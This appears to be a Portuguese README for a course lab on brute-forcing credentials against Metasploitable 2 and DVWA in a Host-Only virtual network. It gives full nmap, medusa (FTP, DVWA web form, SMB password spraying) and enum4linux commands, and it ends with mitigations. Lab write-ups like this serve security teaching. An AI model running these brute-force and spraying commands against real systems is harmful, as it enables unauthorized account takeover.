# dio-brute-force-medusa
# Força Bruta com Kali Linux e Medusa

Repositório do desafio prático da DIO sobre testes de intrusão e auditoria de credenciais em ambiente controlado.

## Ambiente

VirtualBox com duas VMs em rede Host-Only:
* Atacante: Kali Linux (`nmap`, `medusa`, `enum4linux`, `ftp`)
* Alvo: Metasploitable 2

## 1. Reconhecimento

Scan de portas e serviços ativos no alvo:

```bash
nmap -sV <IP-ALVO>
```

![Scan Nmap](images/nmap.png)

## 2. Ataque no FTP

Força bruta na porta 21 usando as wordlists da pasta `/wordlists`:

```bash
medusa -h <IP-ALVO> -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

![Ataque FTP](images/ftp.png)

Validação do acesso com a credencial encontrada (`msfadmin:msfadmin`):

```bash
ftp <IP-ALVO>
```

![Login FTP](images/login ftp.png)

## 3. Ataque Web no DVWA

Automação de login no formulário do DVWA (segurança em *Low*) passando o cookie de sessão `PHPSESSID`:

```bash
medusa -h <IP-ALVO> -u admin -P wordlists/senhas.txt -M web-form -m FORM:"/dvwa/vulnerabilities/brute/":username:password:Login -m FORM-METHOD:GET -m HEADER:"Cookie: PHPSESSID=<SEU_PHPSESSID>; security=low" -m DENY-SIGNAL:"Username and/or password incorrect."
```

![Ataque DVWA](images/dvwa.png)

## 4. Enumeração SMB e Password Spraying

Enumeração dos usuários válidos via SMB:

```bash
enum4linux -U <IP-ALVO>
```

![Enumeração SMB](images/SMB.png)

Password spraying testando uma senha (`msfadmin`) contra a lista de usuários:

```bash
medusa -h <IP-ALVO> -U wordlists/usuarios.txt -p msfadmin -M smbnt
```

![Ataque SMB](images/medusa smb.png)

## Mitigação

* Configurar bloqueio de conta após falhas consecutivas e usar Fail2Ban para banir IPs suspeitos.
* Exigir autenticação multifator (MFA).
* Bloquear o uso de senhas padrão ou fracas.
* Adicionar CAPTCHA e limite de requisições em formulários web.
* Substituir FTP por SFTP/FTPS e restringir acesso ao SMB via firewall.

